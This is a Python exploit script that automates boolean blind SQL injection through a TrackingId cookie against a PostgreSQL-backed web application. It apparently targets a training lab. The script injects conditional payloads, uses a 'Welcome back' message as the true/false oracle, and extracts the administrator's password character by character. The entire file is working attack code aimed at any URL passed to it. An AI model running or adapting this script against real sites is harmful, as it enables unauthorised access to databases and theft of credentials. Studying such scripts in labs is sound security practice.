#!/usr/bin/env python3
import argparse
import sys

from lib import blind
from lib.client import Target
from lib.dialects import POSTGRES

DIALECT = POSTGRES
EXPR = "SELECT password FROM users WHERE username='administrator'"


def build_ask(target: Target, tracking_id: str) -> blind.Ask:
    def ask(condition: str) -> bool:
        payload = f"{tracking_id}' AND {condition}{DIALECT.comment}"
        resp = target.get("/", inject={"TrackingId": payload})
        return "Welcome back" in resp.text
    return ask


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--tracking-id")
    ap.add_argument("--session")
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session) as target:
        tracking_id = args.tracking_id or target.grab_cookie("TrackingId")
        if not tracking_id:
            sys.exit("no TrackingId from server; pass --tracking-id")
        ask = build_ask(target, tracking_id)
        assert ask("1=1") and not ask("1=2"), "database not wired correctly"
        value = blind.extract_string(
            ask, EXPR, DIALECT, on_char=lambda i, c: print(f"[{i:2}] {c!r}")
        )
        print("\nrecovered:", value)


if __name__ == "__main__":
    main()
